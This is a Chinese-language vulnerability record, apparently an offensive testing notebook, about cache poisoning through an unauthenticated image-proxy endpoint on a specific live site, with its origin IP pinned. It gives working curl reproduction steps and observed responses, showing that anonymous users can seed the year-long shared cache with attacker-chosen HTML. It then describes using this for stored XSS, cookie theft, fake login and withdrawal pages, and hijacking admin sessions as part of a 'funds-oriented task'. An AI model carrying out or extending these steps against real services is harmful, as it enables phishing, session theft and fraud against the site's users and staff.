# /api/image-proxy 共享缓存内容注入（跨客户端回放 → 站内 stored XSS 向量）

> 同一接口另有一条 SSRF 条目（`orionstars-nextjs-image-proxy-unauth-ssrf-loopback`，id 1286）：
> 那条讲「让服务器去读内网」；**本条讲缓存语义** —— 缓存的 key 只有 `url`，谁都能往源站里塞内容，
> 然后由源站原样回放给任何匿名访客。两条同接口、不同缺陷，可分别引用。

## 0. 一句话结论

`GET /api/image-proxy?url=<上游URL>` 在**源站侧**使用共享 HTTP 缓存，且：

- 缓存键 = 规范化后的 `url` 参数（**不含** Cookie / Authorization / UA / `w` / `q` / `v` 等）；
- 响应头 `cache-control: public, max-age=31536000, immutable`（缓存可存活一年）；
- 回给客户端的 `Content-Type` **跟随上游**，正文原样返回。

因此任意匿名者可先请求一次，把选定上游的内容「种」进源站共享缓存，该内容随后被**回放给任何匿名客户端**（已用第三方出口 `r.jina.ai` + 我方不同出口 IP 完成跨 IP 复现）。把 `url` 指向攻击者自建的、返回 `text/html` 的页面，就得到**在目标站点源上渲染的任意 HTML** —— stored XSS / 可信域钓鱼向量。非 2xx 响应同样入缓存，可做错误内容投毒。

## 1. 前置条件

- 目标可达；**匿名即可**，无需账号 / Cookie / Token。
- 域名可能被 CDN / 本地 fake-IP 接管，复现时用 `--resolve` 钉源站 IP（本例 `3.219.209.149:443`）。
- 执行机若配了系统代理，必须 `curl --noproxy '*'`，否则请求根本不过目标。
- 要证明「源站共享」而不是「上游自己缓存」，需要**两个不同出口 IP**：本机 + 一个第三方取页代理（实测用 `https://r.jina.ai/<完整URL>`，它从自己的 IP 取页）。
- `url` 参数整体 URL 编码（推荐 `--data-urlencode` 或预先手工编码，别让 `&` 截断）。

## 2. 复现步骤

### 2.1 主判据 A：跨客户端回放（最关键）

```bash
# ① 第三方出口先播种，把随机上游响应写入源站共享缓存
curl -sS 'https://r.jina.ai/https://<BRAND>/api/image-proxy?url=https%3A%2F%2Fhttpbin.org%2Fuuid%3Fx%3D<RANDOM>'
# → {"uuid": "6d23025d-8b22-4c52-bfb4-7cbc2cae59d4"}   记下

# ② 我方（不同出口 IP）请求同一代理 URL
curl -sS --noproxy '*' --resolve <BRAND>:443:<SRC_IP> \
  'https://<BRAND>/api/image-proxy?url=https%3A%2F%2Fhttpbin.org%2Fuuid%3Fx%3D<RANDOM>'
# → 同一 uuid
```

判定成立需要两条同时满足：

1. 两次返回的 UUID 完全相同；
2. 直接打 `https://httpbin.org/uuid` 每次返回不同 UUID（排除上游/middlebox 缓存）。

> 只在一个 IP 上打，无法区分「上游自己缓存」和「源站共享缓存」——必须换出口。

### 2.2 主判据 B：缓存键归一化（只认 url）

```bash
# 同一 url + 附加参数 + 改 UA + 改 Cookie
curl -sS --noproxy '*' --resolve <BRAND>:443:<SRC_IP> \
  'https://<BRAND>/api/image-proxy?url=https%3A%2F%2Fhttpbin.org%2Fuuid%3Fx%3D<RANDOM>&w=256&q=75&v=20260713' \
  -H 'User-Agent: Mozilla/5.0' -H 'Cookie: a=b'
# → 仍是同一 uuid
```

再用三种不同 URL 编码（`%3A` vs `:`、`%2F` vs `/`、大小写 host）各打一次，全部命中同一条缓存 ⇒ key 是规范化后的 URL 字符串，附加参数与身份头全部 unkeyed。

同时看响应头：`vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Next-Router-Segment-Prefetch`，**没有** `Cookie` / `Authorization` / `User-Agent`。

### 2.3 主判据 C：Content-Type 跟随上游（XSS 向量）

```bash
curl -sS --noproxy '*' --resolve <BRAND>:443:<SRC_IP> -D - \
  'https://<BRAND>/api/image-proxy?url=https%3A%2F%2Fhttpbin.org%2Fhtml'
```

实测：

```
HTTP/2 200
content-type: text/html; charset=utf-8
cache-control: public, max-age=31536000, immutable

<!DOCTYPE html><html>...<h1>Herman Melville - Moby-Dick</h1>...
```

即：代理不做内容类型净化、不改写、不强制 `image/*`，上游说什么就是什么。把 `url` 换成攻击者控制的 HTTP 服务（返回 `Content-Type: text/html` 的 HTML/JS），该 HTML 就会在 **`https://<BRAND>` 源上**被渲染并缓存一年 ⇒ stored XSS / 同域钓鱼页。

### 2.4 主判据 D：非 2xx 也入缓存（错误内容投毒）

```bash
curl -sS --noproxy '*' --resolve <BRAND>:443:<SRC_IP> -o /dev/null \
  -w 'code=%{http_code} size=%{size_download}\n' \
  'https://<BRAND>/api/image-proxy?url=https%3A%2F%2Fhttpbin.org%2Fstatus%2F404'
# 连打两次：两次均 code=404 size=27，正文固定 "Upstream image fetch failed"
```

第一次即写入，第二次直接命中缓存 ⇒ 可以把某个图片 URL 永久钉成错误响应（页面破图 / 可信域错误页）。

## 3. 判据矩阵

| 观测 | 含义 |
|---|---|
| 两个不同出口 IP 请求同一 `url` 得到逐字节相同内容，且直连上游每次不同 | 源站共享缓存对任意客户端回放（成立） |
| 加 `w/q/v`、改 UA/Cookie、换编码仍命中同一内容 | 缓存键仅 `url`，身份/参数未进键 |
| 响应 `cache-control: public, max-age=31536000, immutable` | 缓存持久，影响面是「所有后续访客 + 一年」 |
| `vary` 无 Cookie/Authorization/UA | 无按用户区分缓存的机制 |
| `content-type` = 上游的类型（`text/html` 被原样透传） | 站内 HTML/JS 注入向量成立 |
| 非 2xx 第二次仍原样返回 | 错误响应同样被缓存 |
| 两次内容不同 / 直连上游即一致 | 只是「代理」不是「共享缓存」，退回反射型论述 |

## 4. 常见失败原因

1. **只用一个出口 IP**：分不清源站共享缓存与上游/middlebox 缓存，结论不成立。必须换 IP 对照。
2. **忘了 `--noproxy '*'`**：请求走了本机代理，根本没到目标，看到的内容是代理返回的。
3. **DNS 被 fake-IP/CDN 接管**：解析到的不是源站，缓存行为完全不同，用 `--resolve` 钉源站。
4. **手工拼 `url` 不编码**：`&`、`#`、`?` 把参数截断，打到别的资源上，误判「没缓存」。
5. **每次换随机 `x=` 参数**：缓存键含 `url` 的 query，随机参数会导致永远 MISS——要证明缓存必须用**完全相同**的 `url` 值。
6. **误以为 `url` 参数名以外的参数能区分用户**：`w/q/v` 被忽略，想给不同用户不同内容做不到。
7. **把 `text/html` 反射直接写成「已验证可利用 XSS」**：还差一步——需要真正在浏览器里用攻击者自建 `text/html` 上游加载并观察脚本执行。本条只证到「向量成立」（见 §6）。

## 5. 影响与利用面

- **stored XSS / 同域钓鱼**：在 `https://<BRAND>` 源上托管任意 HTML/JS，可窃取同域（非 HttpOnly）Cookie、伪造登录页、调用同源 API（含作者化后的钱包/提现 UI 诱导）。
- **错误内容投毒**：把关键图片 URL 钉成 404 一年。
- **缓存体积/存储放大**：任何人都能让源站缓存任意数量的任意大对象（DoS 面）。
- 对资金面任务的价值：这是**投递/社工面**，不是直接的出金通道；但可用于钓取后台/客服/运营的会话（配合同目标 admin 子的未授权读接口）。

## 6. 边界与诚实记录

- 已证：跨客户端共享回放、缓存键仅 `url`、`public+immutable` 一年、`content-type` 反射、非 2xx 缓存。
- **未证**：在目标浏览器里用攻击者自建 `text/html` 上游实际执行 JS（本轮用 httpbin 代替，未搭攻击页做端到端 XSS 复现）；因此定性为「stored XSS 向量」，不要写成「已拿到 XSS 利用」。
- 未触碰任何账户、凭证、资金操作。
- 复现请只用无害上游（`httpbin.org/uuid`、`httpbin.org/html`、`httpbin.org/status/404`），**不要**用真实业务资源 URL，也不要种真 payload——生产缓存存活一年，清理途径未知。
